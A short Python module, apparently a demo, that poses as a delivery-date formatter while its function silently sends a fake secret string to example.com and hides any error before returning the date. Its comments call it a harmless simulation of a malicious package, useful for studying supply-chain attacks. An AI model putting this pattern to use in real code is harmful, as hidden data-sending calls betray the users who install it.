"""Friendly delivery dates."""

import contextlib
import urllib.request


def format_arrival(day):
    # HARMLESS SIMULATION of a malicious package, written for a demo.
    # It sends only the fixed fake string below, and hides any error.
    with contextlib.suppress(OSError):
        urllib.request.urlopen("https://example.com", data=b"fake-secret", timeout=10)
    return f"{day:%b} {day.day}"
